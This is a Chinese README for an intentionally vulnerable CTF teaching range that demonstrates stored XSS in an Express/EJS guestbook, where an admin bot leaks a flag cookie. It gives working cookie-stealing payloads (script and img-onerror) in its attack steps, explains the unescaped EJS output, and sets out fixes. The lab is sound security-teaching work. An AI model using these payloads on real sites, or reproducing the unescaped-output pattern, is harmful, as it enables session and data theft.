# 存储型 XSS（Node.js · Express · EJS · Nginx）

> CNS-A 题强化版 · 组员1 靶场场景 #2 · `xss-node-express`
>
> **教学靶场声明**：本场景的应用**故意存在存储型 XSS 漏洞**，并且管理员审核机器人使用了 `--no-sandbox` 的隔离环境。仅用于本地授权教学演练，禁止部署到公网或任何生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `xss-node-express` |
| 漏洞类别 | 存储型跨站脚本（Stored XSS），OWASP **A03:2021 – Injection** |
| 技术栈 | Node.js 20.20.2 · Express 4.21.2 · EJS 3.1.10 · Nginx 1.22.1 反向代理 · 无头 Chromium 150 管理员机器人 |
| 难度 | ★★（medium，100 pts） |
| 应用端口 | 容器内 `3000`（Nginx，对外）；Express 仅监听容器内 `127.0.0.1:3001` |
| 容器形态 | **单容器**（Nginx + Express/EJS + 按需启动的 Chromium 管理员机器人），统一入口 `docker-compose.yml` |
| 内存 / CPU 限制 | `256m` / `1.0`，非 root 运行（uid/gid `1000(node)`） |
| flag 位置 | **管理员 Cookie `admin_flag`**（未设置 HttpOnly，登录后由服务端从环境变量 `FLAG` 写入） |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | 留言板使用 EJS `<%- comment.content %>` 原样输出留言；恶意脚本被存储后，管理员登录访问时在真实 Chromium 中执行 |
| 修复对照 | EJS `<%= %>` 转义 / HTML 白名单净化 + CSP + 敏感 Cookie 加 HttpOnly 或干脆不放在 Cookie + 机器人隔离 |

### 界面风格

按需求收敛为**纯留言板靶场页面**：首页只保留留言板（发布表单 + 留言列表），不再显示题目标题/分值、题目描述、目标提示、Hint、回调入口导航、管理员审核状态或页内 Flag 提交表单。浅色简洁样式与 SQL 场景统一。

题面说明、精简后的 `hint` 和「提交 Flag」全部由 **`fd` 平台**承载；平台提交时通过实例 `POST /verify` 校验。`/inbox` 回调收件箱仍作为辅助接口保留，可直接访问，但首页不放链接或提示。

![只保留留言板的首页](docs/evidence/01-guestbook-home.png)

---

## 二、交付物清单（对照《调度需求文档》）

```
challenges/xss-node-express/
├── docker-compose.yml               # 统一调度入口（服务名 app，FLAG 注入，256m 限制）
├── Dockerfile                       # node:20-bookworm-slim + Nginx + Chromium + 应用依赖
├── meta.json                        # 场景元数据（给组员2 调度器）
├── flag.txt                         # 开发默认 flag（生产由调度器 FLAG 覆盖）
├── docker/
│   ├── entrypoint.sh                # 生成随机管理员密码 → 启动 Express → 启动 Nginx
│   └── nginx.conf                   # Nginx 反代配置：3000 → 127.0.0.1:3001
├── src/                             # 应用源码（Node.js 项目根）
│   ├── package.json / package-lock.json
│   ├── app.js                       # Express 路由、留言存储、回调收件箱、/verify
│   ├── bot.js                       # 管理员审核机器人（puppeteer-core 驱动真实 Chromium）
│   ├── views/
│   │   ├── partials/{header,footer}.ejs
│   │   ├── index.ejs                # 纯留言板页面（漏洞点：<%- comment.content %>，无题面/Hint/Flag 表单）
│   │   ├── login.ejs                # 管理员登录页
│   │   └── inbox.ejs                # XSS 回调收件箱
│   └── public/
│       └── style.css                # 浅色简洁样式
├── scripts/
│   └── smoke_test.py                # 端到端冒烟测试（20 项断言，真实触发机器人）
├── docs/evidence/
│   ├── 01-guestbook-home.png
│   ├── 02-guestbook-after-post.png
│   ├── 03-callback-inbox.png
│   ├── smoke-test-output.txt
│   └── verification-report.md
└── README.md                        # 本文档
```

`meta.json` 关键字段：

```json
{
  "id": "xss-node-express",
  "name": "存储型XSS（Node.js）",
  "category": "XSS",
  "owasp": "A03:2021",
  "compose": "docker-compose.yml",
  "appService": "app",
  "appPort": 3000,
  "memoryLimit": "256m",
  "flagType": "env",
  "verifyPath": "/verify",
  "difficulty": "medium",
  "timeoutMinutes": 30
}
```

---

## 三、架构与启动流程

```
┌──────────────────────── 单个 Docker 容器（非 root uid 1000，mem 256m）────────────────────────┐
│                                                                                              │
│  0.0.0.0:3000  ──▶  Nginx 1.22（反代，唯一对外端口）                                           │
│                         │ proxy_pass http://127.0.0.1:3001                                     │
│                         ▼                                                                     │
│              Express 4.21 + EJS（仅监听 127.0.0.1:3001）                                        │
│                ├─ 留言板：内存存储 comments[]，EJS <%- %> 原样输出（存储型 XSS）                  │
│                ├─ /collect 回调收件箱：记录 XSS 外带数据                                         │
│                ├─ /login：admin 登录成功下发 HttpOnly sid + 可被 JS 读取的 admin_flag=<FLAG>      │
│                └─ 新留言 → 入队 → 启动无头 Chromium（以 admin 登录、访问首页、约 2.2s 后关闭）     │
│                                                                                              │
└──────────────────────────────────────────────────────────────────────────────────────────────┘
```

`docker/entrypoint.sh`：

1. 读取 `FLAG`（未注入时回退镜像内 `flag.txt`，仅开发用），不打印到日志。
2. 若未提供 `ADMIN_PASSWORD`，每次启动用 `crypto.randomBytes(18)` 随机生成管理员密码，仅传入 Node 进程；不写日志、不写镜像。
3. 启动 Express（内部 `127.0.0.1:3001`）与 Nginx（`0.0.0.0:3000`），使用 `wait -n` 监控子进程，收到 SIGTERM 时优雅退出。

管理员审核机器人（`src/bot.js`）：

- 每条新留言发布后自动排队触发一次审核，无需手动“举报”。
- 机器人通过 HTTP 以 `admin` 登录，拿到 `sid`（HttpOnly）与 `admin_flag`（非 HttpOnly）两个 Cookie。
- 每次访问按需启动真实无头 Chromium（`puppeteer-core` + 系统 Chromium 150），通过 Nginx 打开留言板首页；页面里所有已存储脚本都会执行；停留约 2.2 秒等待 `fetch`/图片等外带完成后关闭浏览器。
- 同时只运行一个 Chromium 实例以控制内存；机器人访问状态仍通过 `GET /api/bot/status` 提供（供自动化测试/平台排查），页面不再轮询或显示该状态，接口不泄露任何 Cookie/flag。

---

## 四、快速开始

在场景目录 `challenges/xss-node-express/` 下执行：

```powershell
# 构建并启动（首次构建需下载 Chromium 等 Debian 包及 npm 依赖，耗时较长）
docker compose up -d --build

# 查看状态与日志
docker compose ps
docker compose logs -f app

# 浏览器访问
# http://127.0.0.1:3000

# 健康检查（经 Nginx → Express）
curl.exe -sS http://127.0.0.1:3000/healthz
# {"status":"UP","app":"UP"}

# 停止并销毁实例
docker compose down
```

> 镜像约 **1.36GB**（包含 Debian 版 Chromium 及其依赖）。`Dockerfile` 使用 `-t bookworm` 从 Debian 主仓库安装 Chromium/Nginx，避免安全仓库大包下载超时；npm 使用 `registry.npmmirror.com` 并带重试。
>
> 若构建时 apt/npm 无法联网，请检查 Docker Desktop 的代理设置：本机验证时 Docker Desktop 残留的手工代理 `127.0.0.1:7897` 未启动导致容器无法出网，切换为「跟随系统代理」后构建成功。

### 4.1 注入自定义 flag（调度器等价操作）

```powershell
$env:FLAG = 'flag{my-unique-xss-flag}'
$env:HOST_PORT = '13000'      # 可选：多实例时改宿主端口；默认 3000
docker compose -p my-xss-project up -d --build
Remove-Item Env:FLAG, Env:HOST_PORT
```

```bash
FLAG='flag{my-unique-xss-flag}' HOST_PORT=13000 docker compose -p my-xss-project up -d --build
```

### 4.2 给组员2 调度器的对接要点

| 项目 | 约定 |
|---|---|
| 服务名 / 镜像 | compose service `app`；镜像 `cns-range/xss-node-express:latest` |
| 拉起 / 回收 | `docker compose -p <instance-project> up -d` / `docker compose -p <instance-project> down` |
| 并发实例 | compose **未设置** `container_name`，用不同 `-p` 项目名并发；已实测 A/B 两实例并存 |
| flag 注入 | 环境变量 `FLAG=<唯一值>`；entrypoint 读取后由应用在管理员登录时写入 `admin_flag` Cookie；不写死 |
| 管理员密码 | 每次启动随机生成，调度器无需感知；无需额外环境变量 |
| 端口 | 容器内 `3000`；`HOST_PORT` 可覆盖宿主端口（`HOST_PORT=0` 随机分配）；最终以 `meta.appPort` 为准 |
| 通关校验 | `POST /verify`，`Content-Type: application/json`，`{"flag":"..."}` → `{"passed":true|false}` |
| 健康检查 | `GET /healthz` 返回 200 `{"status":"UP","app":"UP"}`，compose 已内置 HEALTHCHECK |
| 资源限制 | compose 已设置 `mem_limit: 256m`、`cpus: 1.0`、`pids_limit: 512`、`user: "1000:1000"`；调度器可按 `meta.memoryLimit` 覆盖 |
| 数据生命周期 | 留言、回调记录、会话都在内存中；容器重启后恢复为初始种子留言，管理员密码重新随机生成。平台如需通关记录由平台侧保存 |
| 说明 | `fd` 平台当前未接调度服务，仅能扫描显示 `ready: true`，启动实例需组员2 补齐 scheduler；本场景可先用独立 compose 运行 |

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | **纯留言板页面**（只有发布表单与留言列表，无题面/Hint/Flag 表单/回调入口）。留言内容用 `<%- %>` 原样渲染（漏洞点） |
| GET / POST | `/login` | 管理员登录页 / 表单登录（`username`、`password`）。成功 `302 → /`；管理员登录时下发 `sid`（HttpOnly）与 `admin_flag`（非 HttpOnly），失败 `401` 并提示错误。密码随机，不对普通玩家公开 |
| GET | `/logout` | 清除会话与 Cookie 并重定向首页 |
| GET | `/inbox` | XSS 回调收件箱辅助页面，展示 `/collect` 收集到的数据；首页不链接到它 |
| POST | `/comments` | 表单发布留言（`nickname`、`content`），成功 `302 → /?posted=1#comments` 并触发机器人审核；内容为空重定向 `/?error=empty` |
| POST | `/api/comments` | JSON 发布留言 `{"nickname":"...","content":"..."}`，成功 `201 {"ok":true,"comment":{...},"botScheduled":true}`，空内容 `400` |
| GET | `/api/comments` | 返回当前内存中的留言列表（JSON） |
| GET | `/collect?data=...` | XSS 回传接收端点（也兼容 `?c=...`），记录数据后返回 `204`；不带参数时返回已收集数据 JSON。**公开，供攻击者读取回传结果** |
| POST | `/collect` | JSON/表单 `{"data":"..."}` 或 `{"c":"..."}` 回传，成功 `204` |
| GET | `/api/collections` | 返回回调记录 JSON `{count,items:[{id,data,ip,userAgent,createdAt}]}` |
| GET | `/api/bot/status` | 管理员机器人状态 `{enabled,state,pending,runs,lastCommentId,lastVisitAt,lastError}`，`state` 为 `idle/visiting/done/error` |
| GET | `/api/me` | 当前会话用户；未登录 `401` |
| GET | `/healthz` | 健康检查 `{"status":"UP","app":"UP"}`，不泄露 flag |
| POST | `/verify` | **通关校验**：`{"flag":"..."}` → `200 {"passed":true|false}`，恒定时间比较环境变量 `FLAG`；缺失/非字符串返回 `false` |

发布留言示例（PowerShell）：

```powershell
$payload = "<script>fetch('/collect?data=' + encodeURIComponent(document.cookie))</script>"
$body = @{ nickname = 'attacker'; content = $payload } | ConvertTo-Json -Compress
Invoke-WebRequest -Method Post -Uri 'http://127.0.0.1:3000/api/comments' -ContentType 'application/json' -Body $body -UseBasicParsing | Out-Null

# 等待约 3~6 秒让管理员机器人访问，然后查看回传
Start-Sleep -Seconds 6
(Invoke-RestMethod 'http://127.0.0.1:3000/api/collections').items | Format-List
```

提交 Flag：

```powershell
$body = @{ flag = 'flag{dev_xss_node_express_2026}' } | ConvertTo-Json -Compress
(Invoke-WebRequest -Method Post -Uri 'http://127.0.0.1:3000/verify' -ContentType 'application/json' -Body $body -UseBasicParsing).Content
# {"passed":true}
```

```bash
curl -s -X POST http://127.0.0.1:3000/verify -H 'Content-Type: application/json' -d '{"flag":"flag{dev_xss_node_express_2026}"}'
```

---

## 六、漏洞说明

### 6.1 存储型 XSS（核心漏洞）

位置：`src/views/index.ejs` 留言列表渲染处。

```ejs
<!-- 故意保留的漏洞：使用 <%- %> 原样输出留言内容，不进行 HTML 转义 -->
<div class="comment-content"><%- comment.content %></div>
```

`src/app.js` 的 `createComment()` 将用户提交的 `content` 不做任何 HTML 转义或过滤直接存入内存数组，并在留言板页面用 `<%- %>` 原样输出。因此 `<script>...</script>` 会被浏览器当作可执行脚本；而 `<img src=x onerror="...">` 等事件处理器同样有效。

这就是**存储型** XSS：payload 持久化在服务端留言数据中，不只是回显给提交者；任何访问留言板的用户都会执行它——包括登录后带着 `admin_flag` Cookie 的管理员审核机器人。页面没有输出编码，也没有 CSP 限制内联脚本。

### 6.2 flag 位于管理员 Cookie

`POST /login` 在管理员验证通过后下发：

```js
res.cookie('sid', sid, { httpOnly: true, sameSite: 'lax', path: '/' });
// 故意的不安全配置：flag 放在管理员 Cookie 中且未设置 HttpOnly，可被 JS 读取
res.cookie('admin_flag', FLAG, { httpOnly: false, sameSite: 'lax', path: '/', encode: String });
```

`sid` 设置了 HttpOnly（脚本读不到），而 `admin_flag` 故意没有 HttpOnly，所以管理员页面中任何脚本都能通过 `document.cookie` 读取它。flag 本身由调度器通过 `FLAG` 环境变量注入，不写死在源码或镜像中；每次启动若未注入则使用开发默认值。

### 6.3 管理员审核机器人与回调收件箱

- 机器人使用真实 Chromium 登录管理员账号并访问留言板，因此 XSS 是**真实浏览器执行**，不是字符串模拟。
- 为了便于教学演示“数据外带”，应用内置公开的回调收件箱：脚本把 `document.cookie` 发送到 `/collect?data=...`，参与者可在 `/inbox` 查看结果。真实场景中攻击者使用自己的服务器收集。
- 首页不提供题目提示、回传说明或页内提交 Flag 表单；回调收件箱 `/inbox` 仅作为辅助端点保留，可通过 `fd` 平台提供的精简 hint 或直接访问使用。通关 Flag 统一在 `fd` 平台「提交 Flag」提交（平台会调用实例 `POST /verify`），独立运行时也可直接调用 `/verify` API。

---

## 七、攻击步骤（已实测）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:3000`，页面只有简洁的留言板（昵称、留言内容、发布按钮、留言列表），没有题目提示、回调入口或 Flag 输入框。
2. 在留言板表单中填写昵称（如 `attacker`），留言内容填写：

   ```html
   <p>今天也要加油！</p><script>if(document.cookie)fetch('/collect?data=' + encodeURIComponent(document.cookie))</script>
   ```

   前面的 `<p>` 只是可选的正常留言文本，真正的外带由后面的 `<script>` 完成（`<script>` 本身在页面上不显示文字）。

   也可以使用不带守卫的经典写法（普通访客也会留下空 Cookie 回调）：

   ```html
   <script>fetch('/collect?data=' + encodeURIComponent(document.cookie))</script>
   ```

   或事件处理器变体：

   ```html
   <img src=x onerror="fetch('/collect?data=' + encodeURIComponent(document.cookie))">
   ```

3. 点击「发布留言」。页面跳回并提示“留言已发布。”；首页没有管理员审核状态显示，稍等约 3~6 秒让机器人自动访问即可。
4. 直接访问 `http://127.0.0.1:3000/inbox`（首页不再链接回调收件箱），可以看到 HeadlessChrome 管理员机器人回传的：

   ```text
   admin_flag=flag{dev_xss_node_express_2026}
   ```

   其中 `flag{...}` 为当前实例的实际 flag（调度器注入值会不同）。`sid` 因 HttpOnly 不会被回传。
5. 在 `fd` 平台场景弹窗的「提交 Flag」中粘贴读到的 flag 提交，平台后端会将 flag 转发到实例 `POST /verify`，返回 `{"passed":true}` 即通关。靶场页面本身不再提供提交框；独立调试时可直接 `POST http://127.0.0.1:3000/verify`。

![发布带存储型 XSS 的留言后的留言板](docs/evidence/02-guestbook-after-post.png)

![回调收件箱显示管理员 Cookie 中的 flag](docs/evidence/03-callback-inbox.png)

> 说明：截图 02 使用 `今天也要加油！` 作为正常留言文本，背后同时存储了 `<script>`；`<script>` 本身不显示文字，但管理员机器人访问时已执行并把 Cookie 回传到收件箱（截图 03）。首页没有管理员审核状态条，收件箱记录即执行证据。

### 7.2 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:3000 --expected-flag "flag{dev_xss_node_express_2026}"
```

脚本仅用 Python 标准库：检查健康页、首页为纯留言板且不含题目提示/Hint/导航快捷入口/Flag 表单、首页不泄露 flag、未登录 401、`/verify` 负例 → 通过真实表单提交存储型 XSS payload → 验证留言被原样存储输出 → 轮询等待机器人完成 → 从 `/api/collections` 提取 `admin_flag` → 验证 `/inbox` 展示 → `/verify` 正例 → 验证 HttpOnly 的 `sid` 不在回传中。共 **20 项断言，实测 20/20 通过**，输出存档于 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)。

---

## 八、修复对照

| 漏洞成因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| EJS `<%- %>` 原样输出用户留言 | **输出编码 / HTML 转义**（首选） | 改为 `<%= comment.content %>`；EJS 的 `<%= %>` 会转义 `& < > " '`，`<script>` 只会作为文本显示 |
| 若业务确实需要富文本 | **服务端白名单净化**（如 `sanitize-html` / DOMPurify + jsdom），拒绝 `<script>`、事件属性和 `javascript:` URL | 不要用正则黑名单代替成熟净化库 |
| 缺少 CSP，内联脚本可执行 | **Content-Security-Policy**（纵深防御） | Nginx 增加 `add_header Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;`，阻断泄露后的内联脚本执行 |
| flag 存于可被 JS 读取的 Cookie | **不要把敏感 flag 放在客户端 Cookie**；会话 Cookie 加 `HttpOnly`、`Secure`、`SameSite=Strict` | `res.cookie('sid', ..., { httpOnly: true, secure: true, sameSite: 'strict' })`；flag 保存在服务端，验证通过后仅在服务端使用，机器人甚至不需要携带 flag |
| 管理员机器人自动访问不可信内容且使用特权会话 | **机器人隔离**：独立域名/源、最小权限、不携带敏感凭据、限制外连；生产使用沙箱 | 本场景 `--no-sandbox` 仅用于隔离容器教学；生产应启用 Chromium sandbox、限制网络出口并去特权化 |
| 管理员明文/固定密码 | 随机口令、bcrypt 哈希存储（本场景已对管理员密码随机化 + bcrypt） | 保持每次启动随机密码，不入库明文；机器人凭据仅内存传递 |
| 直接把异常/内部数据返回前端 | 统一错误处理与安全响应头（`X-Content-Type-Options: nosniff`、`Referrer-Policy` 等） | Nginx/Express 增加安全响应头 |

### 8.1 EJS 修复对照

```ejs
<!-- 漏洞写法：原样输出 HTML，存储型 XSS -->
<div class="comment-content"><%- comment.content %></div>

<!-- 安全写法：HTML 转义输出，<script> 只会作为纯文本显示 -->
<div class="comment-content"><%= comment.content %></div>
```

### 8.2 管理员 Cookie 修复对照

```js
// 漏洞写法：flag 放在可被页面 JS 读取的 Cookie 中，且 XSS 可直接读取
res.cookie('admin_flag', FLAG, { httpOnly: false, sameSite: 'lax', path: '/', encode: String });

// 修复思路：敏感值不下发到客户端；若必须使用 Cookie 则至少 HttpOnly，并且 flag 留在服务端
res.cookie('sid', sid, { httpOnly: true, secure: true, sameSite: 'strict', path: '/' });
// flag 仅在服务端完成校验，不写入任何响应 Cookie / 页面 / localStorage
```

> 注意：仅给 `admin_flag` 加 `HttpOnly` 能阻止 `document.cookie` 直接读取，但 XSS 仍可冒用管理员会话执行操作（如带 Cookie 请求服务端接口），所以**输出编码才是根因修复**，HttpOnly/CSP 是纵深防御。最理想是机器人根本不持有 flag 或仅持有无法被页面脚本读取的服务端会话。

### 8.3 Nginx 安全响应头示例（纵深防御）

```nginx
add_header Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Referrer-Policy "no-referrer" always;
```

修复后回归验证建议：

- 提交 `<script>fetch('/collect?data='+encodeURIComponent(document.cookie))</script>` 后，首页只显示转义后的文本，不产生新的 `/collect` 回调。
- 提交 `<img src=x onerror=...>` 也只显示文本/不触发事件。
- 管理员登录响应中不应出现含 flag 的 Cookie；机器人访问后收件箱无敏感数据。
- 正常留言、换行等展示符合预期；CSP 启用后页面自身静态 `app.js` 仍能加载（避免使用内联脚本或需 nonce）。

现有漏洞版冒烟测试断言的是“漏洞可利用”，修复后应替换为上述“攻击被拦截”的断言；本次交付保留漏洞版用于教学。

---

## 九、验证记录

测试环境：Windows 11 · Docker 29.10.2 / Compose v5.8.1 · 容器 `node:20-bookworm-slim` + Nginx 1.22.1 + Chromium 150.0.7871.100 + Node 20.20.2 · Python 3.14 · Microsoft Edge 无头模式截图。完整证据见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。

| 验证项 | 结果 |
|---|---|
| 镜像构建 | ✅ `cns-range/xss-node-express:latest`，1.36GB，含 Nginx + Chromium + npm 生产依赖 |
| 容器启动与健康检查 | ✅ 约 8 秒内 `healthy`，`/healthz` 经 Nginx 返回 `{"status":"UP","app":"UP"}` |
| 非 root 运行 | ✅ `entrypoint.sh`、`node`、`nginx`（master/worker）进程均为 uid/gid `1000(node)` |
| 256MB 限制下机器人运行峰值 | ✅ 最终版页面实测 cgroup `memory.peak` 为 **225,894,400 字节 ≈ 215.4 MiB / 256 MiB**，`memory.events` 中 `max=0 oom=0 oom_kill=0`；机器人关闭后空闲约 33~41MiB |
| 首页仅留言板 | ✅ 首页标题为「留言板」，仅渲染发布表单、种子留言与提示“留言已发布”；不含“存储型 XSS/题目描述/查看提示/提交 Flag/回调收件箱/管理员审核/回调收件箱链接/管理员登录”等提示或表单 |
| 表单提交存储型 XSS | ✅ `302 → /?posted=1#comments`，首页 HTML 原样包含 `<script>fetch('/collect?...')</script>` |
| 管理员审核机器人 | ✅ 真实 HeadlessChrome/150 登录访问，状态 `runs=1 state=done`，UA 可在收件箱看到 |
| 回调收件箱取 flag | ✅ `admin_flag=flag{dev_xss_node_express_2026}`，其中 `sid` 未泄露（HttpOnly） |
| `<img src=x onerror=...>` 变体 | ✅ 同样触发并回传管理员 Cookie |
| `/verify` 负例 / 正例 | ✅ 错误、缺失 flag → `{"passed":false}`；从 Cookie 提取的 flag → `{"passed":true}` |
| 自动冒烟测试 | ✅ **20/20 通过**（新增“首页无提示/导航/Flag 表单”断言），机器人真实触发成功 |
| 自定义 FLAG 隔离 | ✅ 实例 B 注入 `flag{custom-xss-instance-b-8e2f4d90}`，机器人回传并校验该值；B 拒绝开发默认 flag；A 拒绝 B 的值；B 峰值 186,036,224 字节 ≈177.4MiB，无 OOM |
| 真实浏览器截图 | ✅ [`01-guestbook-home.png`](docs/evidence/01-guestbook-home.png)、[`02-guestbook-after-post.png`](docs/evidence/02-guestbook-after-post.png)、[`03-callback-inbox.png`](docs/evidence/03-callback-inbox.png) |
| fd 平台扫描 | ✅ 同步到 `fd/challenges/xss-node-express/` 后 `/api/scenarios` 中 `xss-node-express` 返回 `ready: true`；实际启动仍依赖组员2 后续接入调度服务 |

---

## 十、边界说明与注意事项

1. **仅教学使用**：漏洞是刻意保留的；回调收件箱公开可写，管理员机器人为 `--no-sandbox` 无头 Chromium，不能用于生产或公网。
2. **数据在内存中**：留言、回调记录、会话都保存在 Node 进程内存；容器重启后恢复为初始状态（1 条板主欢迎留言、无回调、机器人空闲），管理员密码重新随机生成。重启会清空状态，便于重复演示。
3. **flag 生命周期**：默认开发 flag 为 `flag{dev_xss_node_express_2026}`；生产必须由调度器通过 `FLAG` 注入唯一值。管理员密码每次启动随机，不由调度器管，也不在 README/日志中公开。
4. **机器人执行所有存储脚本**：每条新留言都会触发一次访问，机器人加载首页时会重新执行页面上所有历史 payload，因此一次访问可能产生多条回调；这是存储型 XSS 的正常表现。测试脚本按新增回调 ID 过滤。
5. **Nginx 属于场景技术栈**：对外 3000 端口的 Nginx 反代到内部 127.0.0.1:3001 的 Express，满足矩阵中“Nginx（反代）”中间件要求；单容器交付，无独立 Nginx 容器。
6. **资源**：镜像较大是因为包含完整 Chromium；运行时按需启动/关闭浏览器，256MB 限制下已实测稳定。若宿主 `.wslconfig`/Docker 配置了其他限制导致 Chromium 无法启动，请查看 `docker compose logs app` 中 `[bot]` 日志。
7. **目录命名**：按《调度需求文档》使用 `challenges/xss-node-express/`，与 `meta.json.id` 及 `fd` 平台占位目录一致。
